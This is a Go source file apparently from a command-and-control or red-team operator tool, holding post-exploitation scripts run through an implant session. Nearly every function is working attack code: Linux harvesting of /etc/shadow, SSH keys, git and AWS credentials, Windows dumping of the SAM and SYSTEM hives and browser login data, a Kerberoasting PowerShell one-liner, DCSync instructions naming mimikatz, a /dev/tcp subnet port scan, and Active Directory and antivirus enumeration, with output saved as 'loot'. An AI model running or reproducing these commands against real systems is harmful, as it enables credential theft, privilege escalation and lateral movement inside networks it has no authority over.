package app

import (
	"fmt"
	"strings"
)

// ─── Credential Harvesting Scripts ────────────────────────────────────────────

// ScriptHarvestCreds searches for credentials on the target.
func (a *App) ScriptHarvestCreds(sessionID string) ScriptResult {
	a.audit.log("script-harvest-creds", sessionID, "")

	checks := []string{
		"echo '=== /etc/shadow ===' && cat /etc/shadow 2>/dev/null | head -20 || echo 'no access'",
		"echo '=== SSH Keys ===' && find / -name 'id_rsa' -o -name 'id_ed25519' 2>/dev/null",
		"echo '=== .bash_history ===' && find /home /root -name '.bash_history' -exec head -20 {} \\; 2>/dev/null",
		"echo '=== Environment files ===' && find / -name '.env' -o -name '*.conf' 2>/dev/null | head -10",
		"echo '=== Git credentials ===' && find / -name '.git-credentials' -exec cat {} \\; 2>/dev/null",
		"echo '=== AWS credentials ===' && find / -name 'credentials' -path '*/.aws/*' -exec cat {} \\; 2>/dev/null",
	}

	fullCmd := strings.Join(checks, " ; ")
	output, ferr := a.executeShellCmd(sessionID, fullCmd)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	lootMsg := a.saveHarvestToLoot(sessionID, "linux", output)
	return ScriptResult{Success: true, Output: output + lootMsg}
}

// ─── Network Enumeration Scripts ──────────────────────────────────────────────

// ScriptNetworkScan does a quick port scan of a subnet from the implant.
func (a *App) ScriptNetworkScan(sessionID, subnet string, ports string) ScriptResult {
	a.audit.log("script-network-scan", sessionID, subnet)

	if subnet == "" {
		subnet = "192.168.50"
	}
	if ports == "" {
		ports = "22 80 443 445 3306 2375 3000 8080"
	}

	portList := strings.Fields(ports)
	var scanCmds []string
	for _, port := range portList {
		scanCmds = append(scanCmds, fmt.Sprintf(
			"for ip in $(seq 1 254); do (echo >/dev/tcp/%s.$ip/%s 2>/dev/null && echo \"%s.$ip:%s OPEN\") & done",
			subnet, port, subnet, port))
	}
	scanCmds = append(scanCmds, "wait")

	fullCmd := strings.Join(scanCmds, " ; ")
	output, ferr := a.executeShellCmd(sessionID, fullCmd)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	return ScriptResult{Success: true, Output: output}
}

// ─── Windows Credential Harvesting ────────────────────────────────────────────

// ScriptWinHarvestCreds enumerates Windows credentials.
func (a *App) ScriptWinHarvestCreds(sessionID string) ScriptResult {
	a.audit.log("script-win-harvest", sessionID, "")
	checks := []string{
		`echo === Cached Credentials === & cmdkey /list`,
		`echo === SAM Backup === & reg save HKLM\SAM C:\Windows\Temp\sam.bak /y 2>nul && echo SAM saved to C:\Windows\Temp\sam.bak`,
		`echo === SYSTEM Backup === & reg save HKLM\SYSTEM C:\Windows\Temp\sys.bak /y 2>nul && echo SYSTEM saved to C:\Windows\Temp\sys.bak`,
		`echo === WiFi Passwords === & netsh wlan show profiles 2>nul`,
		`echo === AutoLogon === & reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" 2>nul | findstr /i "Default"`,
		`echo === DPAPI Master Keys === & dir /b C:\Users\*\AppData\Roaming\Microsoft\Protect\* 2>nul`,
		`echo === Browser Data === & dir /b /s "C:\Users\*\AppData\Local\Google\Chrome\User Data\Default\Login Data" 2>nul`,
		`echo === Unattend Files === & type C:\Windows\Panther\unattend.xml 2>nul | findstr /i "password"`,
	}
	cmd := strings.Join(checks, " & ")
	output, ferr := a.executeShellCmd(sessionID, cmd)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	lootMsg := a.saveHarvestToLoot(sessionID, "windows", output)
	return ScriptResult{Success: true, Output: output + lootMsg}
}

// ScriptKerberoast requests TGS tickets for offline cracking.
func (a *App) ScriptKerberoast(sessionID string) ScriptResult {
	a.audit.log("script-kerberoast", sessionID, "")
	ps := `powershell -c "Add-Type -AssemblyName System.IdentityModel; $spns = ([adsisearcher]'(&(objectCategory=user)(servicePrincipalName=*))').FindAll(); foreach($s in $spns){$u=$s.Properties['samaccountname'][0];$spn=($s.Properties['serviceprincipalname']|Select -First 1);Write-Host \"SPN: $spn ($u)\";try{$ticket=New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $spn;Write-Host '[+] Ticket requested'}catch{Write-Host '[-] Failed'}}"`
	output, ferr := a.executeShellCmd(sessionID, ps)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	lootMsg := a.saveHarvestToLoot(sessionID, "kerberoast", output)
	return ScriptResult{Success: true, Output: output + lootMsg}
}

// ScriptDCSync displays instructions for DCSync (requires mimikatz or impacket).
// NOTE: This is an INSTRUCTIONAL STUB — it does not perform the actual DCSync.
// The operator must run mimikatz or impacket-secretsdump manually.
func (a *App) ScriptDCSync(sessionID string) ScriptResult {
	a.audit.log("script-dcsync", sessionID, "")
	ps := `powershell -c "echo '[!] DCSync — INSTRUCTIONAL ONLY (requires mimikatz or impacket)'; echo ''; echo 'Option 1 — From Kali (impacket):'; echo '  impacket-secretsdump DOMAIN/user:pass@DC_IP'; echo ''; echo 'Option 2 — On target (mimikatz via Sliver extension):'; echo '  ext mimikatz lsadump::dcsync /domain:DOMAIN /user:krbtgt'; echo ''; echo 'Option 3 — Upload mimikatz manually and run from this session.'"`
	output, ferr := a.executeShellCmd(sessionID, ps)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	lootMsg := a.saveHarvestToLoot(sessionID, "dcsync", output)
	return ScriptResult{Success: true, Output: output + lootMsg}
}

// ─── Windows/AD Enumeration ───────────────────────────────────────────────────

// ScriptADEnum enumerates Active Directory objects.
func (a *App) ScriptADEnum(sessionID string) ScriptResult {
	a.audit.log("script-ad-enum", sessionID, "")
	checks := []string{
		`echo === Domain Info === & echo %USERDOMAIN% / %USERDNSDOMAIN% & echo LogonServer: %LOGONSERVER%`,
		`echo === Domain Admins === & net group "Domain Admins" /domain 2>nul`,
		`echo === Domain Users === & net user /domain 2>nul`,
		`echo === Domain Computers === & net group "Domain Computers" /domain 2>nul`,
		`echo === Trust Relationships === & nltest /domain_trusts 2>nul`,
		`echo === GPO List === & gpresult /r 2>nul`,
		`echo === SPNs (Kerberoastable) === & setspn -T * -Q */* 2>nul`,
	}
	cmd := strings.Join(checks, " & ")
	output, ferr := a.executeShellCmd(sessionID, cmd)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	return ScriptResult{Success: true, Output: output}
}

// ScriptWinLocalEnum does local Windows enumeration.
func (a *App) ScriptWinLocalEnum(sessionID string) ScriptResult {
	a.audit.log("script-win-local-enum", sessionID, "")
	checks := []string{
		`echo === System Info === & systeminfo | findstr /i "OS Name\|OS Version\|System Type\|Domain"`,
		`echo === Current User === & whoami /all`,
		`echo === Local Admins === & net localgroup Administrators`,
		`echo === Network === & ipconfig /all | findstr /i "IPv4\|Subnet\|Gateway\|DNS"`,
		`echo === Connections === & netstat -ano | findstr ESTABLISHED`,
		`echo === Running Services === & net start`,
		`echo === AV/EDR === & wmic /namespace:\\root\SecurityCenter2 path AntiVirusProduct get displayName,productState 2>nul`,
		`echo === Firewall === & netsh advfirewall show allprofiles state`,
	}
	cmd := strings.Join(checks, " & ")
	output, ferr := a.executeShellCmd(sessionID, cmd)
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}
	return ScriptResult{Success: true, Output: output}
}
